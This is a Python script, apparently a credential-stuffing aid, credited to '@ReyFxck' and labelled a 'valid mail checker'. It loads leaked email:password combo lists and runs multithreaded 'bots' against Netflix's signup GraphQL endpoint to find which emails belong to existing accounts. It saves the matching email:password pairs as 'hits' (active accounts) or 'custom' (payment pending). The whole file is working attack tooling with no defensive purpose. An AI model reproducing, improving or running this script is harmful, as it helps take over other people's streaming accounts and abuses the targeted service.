import requests
import json
import sys
import os
import time
from datetime import datetime
import threading
from concurrent.futures import ThreadPoolExecutor

# --- 1. CONFIGURAÇÃO GERAL E CORES ---
COMBO_DIR = "/sdcard/combo"
RESULTS_DIR = "/sdcard/results"
os.makedirs(COMBO_DIR, exist_ok=True)
os.makedirs(RESULTS_DIR, exist_ok=True)
timestamp = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")

banner = """
    \033[38;5;88m'##::: ##:'########:'########:'########:'##:::::::'####:'##::::'##:\033[0m
    \033[38;5;88m ###:: ##: ##.....::... ##..:: ##.....:: ##:::::::. ##::. ##::'##::\033[0m
    \033[38;5;124m ####: ##: ##:::::::::: ##:::: ##::::::: ##:::::::: ##:::. ##'##:::\033[0m
    \033[38;5;124m ## ## ##: ######:::::: ##:::: ######::: ##:::::::: ##::::. ###::::\033[0m
    \033[38;5;160m ##. ####: ##...::::::: ##:::: ##...:::: ##:::::::: ##:::: ## ##:::\033[0m
    \033[38;5;160m ##:. ###: ##:::::::::: ##:::: ##::::::: ##:::::::: ##::: ##:. ##::\033[0m
    \033[38;5;196m ##::. ##: ########:::: ##:::: ##::::::: ########:'####: ##:::. ##:\033[0m
    \033[38;5;196m..::::..::........:::::..:::::..::::::::........::....::..:::::..::\033[0m

\033[38;5;123m Python Script BY @ReyFxck Valid Mail Checker.\033[0m\n"""

class Colors:
    RESET = '\033[0m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'

# --- 2. FUNÇÕES E LÓGICA ---

def escolher_arquivos():
    """Permite ao usuário escolher o combo e o número de bots."""
    print(banner)
    # Escolha do Combo
    print(f"{Colors.CYAN}--- Arquivos de combo encontrados ---{Colors.RESET}")
    try:
        combos = [f for f in os.listdir(COMBO_DIR) if os.path.isfile(os.path.join(COMBO_DIR, f))]
        if not combos:
            print(f"{Colors.RED}Nenhum arquivo encontrado em '{COMBO_DIR}'.{Colors.RESET}")
            return None, None
        
        for i, combo_file in enumerate(combos):
            print(f"  {Colors.YELLOW}[{i + 1}]{Colors.RESET} - {Colors.WHITE}{combo_file}{Colors.RESET}")
        
        combo_path = None
        while not combo_path:
            try:
                escolha = int(input(f"\n{Colors.CYAN}> Digite o número do combo: {Colors.RESET}"))
                if 1 <= escolha <= len(combos):
                    combo_path = os.path.join(COMBO_DIR, combos[escolha - 1])
                else:
                    print(f"{Colors.RED}Número inválido.{Colors.RESET}")
            except ValueError:
                print(f"{Colors.RED}Entrada inválida.{Colors.RESET}")

        # Escolha dos Bots
        num_bots = 0
        while not (1 <= num_bots <= 20):
            try:
                num_bots = int(input(f"{Colors.CYAN}> Digite o número de bots (1-20): {Colors.RESET}"))
                if not (1 <= num_bots <= 20):
                    print(f"{Colors.RED}O limite de bots é 20.{Colors.RESET}")
            except ValueError:
                print(f"{Colors.RED}Entrada inválida.{Colors.RESET}")
        
        os.system('cls' if os.name == 'nt' else 'clear')
        return combo_path, num_bots

    except FileNotFoundError:
        print(f"{Colors.RED}O diretório '{COMBO_DIR}' não foi encontrado.{Colors.RESET}")
        return None, None

def verificar_email(email):
    """Verifica um e-mail com resiliência à conexão."""
    while True:
        try:
            session = requests.Session()
            session.headers['User-Agent'] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"
            
            landing_url = "https://www.netflix.com/br/"
            response_get = session.get(landing_url, timeout=15)
            response_get.raise_for_status()
            
            flwssn_cookie_value = session.cookies.get('flwssn')
            if not flwssn_cookie_value:
                return "FAIL", "CookieError"
                
            graphql_url = "https://web.prod.cloud.netflix.com/graphql"
            payload = {
              "operationName": "CLCSWebInitSignup",
              "variables": {"inputUserJourneyNode": "WELCOME", "locale": "pt-BR", "inputFields": [{"name": "flwssn", "value": {"stringValue": flwssn_cookie_value}}, {"name": "email", "value": {"stringValue": email}}]},
              "extensions": {"persistedQuery": {"id": "216994f2-8e63-4f2c-ba59-fc2e396e906d", "version": 102}}
            }
            post_headers = {'Content-Type': "application/json", 'origin': "https://www.netflix.com", 'referer': landing_url}
            
            response_post = session.post(graphql_url, data=json.dumps(payload), headers=post_headers, timeout=15)
            response_json = response_post.json()
            
            clcs_data = response_json.get("data", {}).get("clcsWebInitSignup")
            if clcs_data:
                location = clcs_data.get("location", "N/A")
                if location == "LOGIN": return "HIT", location
                if location in ["PAYMENT", "BILLING", "MEMBERSHIP", "PLAN_SELECTION"]: return "CUSTOM", location
            
            return "FAIL", clcs_data.get("location", "N/A") if clcs_data else "NO_DATA"

        except requests.exceptions.ConnectionError:
            sys.stdout.write(f"\r{Colors.YELLOW}Sem conexão com a internet. Tentando novamente em 10 segundos...{' '*20}{Colors.RESET}\r")
            sys.stdout.flush()
            time.sleep(10)
        except Exception:
            return "FAIL", "RequestError"

# --- 3. PROCESSAMENTO E THREADING ---

# Variáveis globais para contagem e travas
counts = {"hits": 0, "custom": 0, "fails": 0, "checked": 0}
print_lock = threading.Lock()
file_lock = threading.Lock()

def processar_linha(linha, total_linhas, hits_filepath, custom_filepath):
    """Função que cada 'bot' (thread) executará."""
    linha = linha.strip()
    if ':' not in linha:
        with print_lock:
            counts["fails"] += 1
            counts["checked"] += 1
        return

    email, senha = linha.split(':', 1)
    
    try:
        resultado, location = verificar_email(email)
        
        with print_lock:
            if resultado == "HIT":
                counts['hits'] += 1
                print(f"\r{Colors.GREEN}[HIT] -> {email} | Conta Ativa (Location: {location}){' '*20}{Colors.RESET}")
            elif resultado == "CUSTOM":
                counts['custom'] += 1
                print(f"\r{Colors.YELLOW}[CUSTOM] -> {email} | Pagamento Pendente (Location: {location}){' '*20}{Colors.RESET}")
            else:
                counts['fails'] += 1
            counts["checked"] += 1

        if resultado in ["HIT", "CUSTOM"]:
            filepath = hits_filepath if resultado == "HIT" else custom_filepath
            with file_lock:
                with open(filepath, 'a', encoding='utf-8') as f:
                    f.write(f"{email}:{senha}\n")

    except Exception:
        with print_lock:
            counts['fails'] += 1
            counts["checked"] += 1

def main():
    combo_filepath, num_bots = escolher_arquivos()
    if not combo_filepath: return

    hits_filepath = os.path.join(RESULTS_DIR, f"hits_{timestamp}.txt")
    custom_filepath = os.path.join(RESULTS_DIR, f"custom_{timestamp}.txt")
    
    print(banner)
    print(f"{Colors.CYAN}{'='*60}{Colors.RESET}")
    print(f"{Colors.WHITE}--- INICIANDO PROCESSAMENTO COM {num_bots} BOTS ---{Colors.RESET}")
    print(f"{Colors.WHITE}Lendo de: {Colors.CYAN}{os.path.basename(combo_filepath)}{Colors.RESET}")
    print(f"{Colors.WHITE}Salvando Hits em: {Colors.GREEN}{os.path.basename(hits_filepath)}{Colors.RESET}")
    print(f"{Colors.WHITE}Salvando Custom em: {Colors.YELLOW}{os.path.basename(custom_filepath)}{Colors.RESET}")
    print(f"{Colors.CYAN}{'='*60}{Colors.RESET}\n")

    try:
        with open(combo_filepath, 'r', encoding='utf-8', errors='ignore') as f:
            linhas = f.readlines()
        total_linhas = len(linhas)
    except Exception as e:
        print(f"{Colors.RED}Erro ao ler o arquivo de combo: {e}{Colors.RESET}")
        return

    with ThreadPoolExecutor(max_workers=num_bots) as executor:
        # Submete as tarefas para as threads
        futures = [executor.submit(processar_linha, linha, total_linhas, hits_filepath, custom_filepath) for linha in linhas]
        
        # Loop para atualizar a tela de status enquanto as threads trabalham
        while counts["checked"] < total_linhas:
            status_line = (
                f"\r{Colors.WHITE}[ {counts['checked']}/{total_linhas} ] "
                f"{Colors.GREEN}Hits: {counts['hits']} | "
                f"{Colors.YELLOW}Custom: {counts['custom']} | "
                f"{Colors.RED}Fails: {counts['fails']} | "
                f"{Colors.WHITE}Processando...{Colors.RESET}"
            )
            sys.stdout.write(status_line)
            sys.stdout.flush()
            time.sleep(0.1)

    # Relatório Final
    print(f"\r{' '*120}\r", end="") # Limpa a linha de status final
    print(f"\n{Colors.CYAN}{'='*60}{Colors.RESET}")
    print(f"{Colors.WHITE}--- PROCESSAMENTO FINALIZADO ---{Colors.RESET}")
    print(f"{Colors.WHITE}Total de linhas: {Colors.CYAN}{total_linhas}{Colors.RESET}")
    print(f"{Colors.GREEN}HITS (Contas ativas): {counts['hits']}{Colors.RESET}")
    print(f"{Colors.YELLOW}CUSTOM (Contas com problema de pagamento): {counts['custom']}{Colors.RESET}")
    print(f"{Colors.RED}FAILS (Contas não encontradas ou erros): {counts['fails']}{Colors.RESET}")
    print(f"{Colors.WHITE}Resultados salvos na pasta: '{Colors.CYAN}{RESULTS_DIR}/{Colors.RESET}'")
    print(f"{Colors.CYAN}{'='*60}{Colors.RESET}")

if __name__ == "__main__":
    main()
    print(f"\n{Colors.CYAN}--- SCRIPT FINALIZADO. ---{Colors.RESET}")
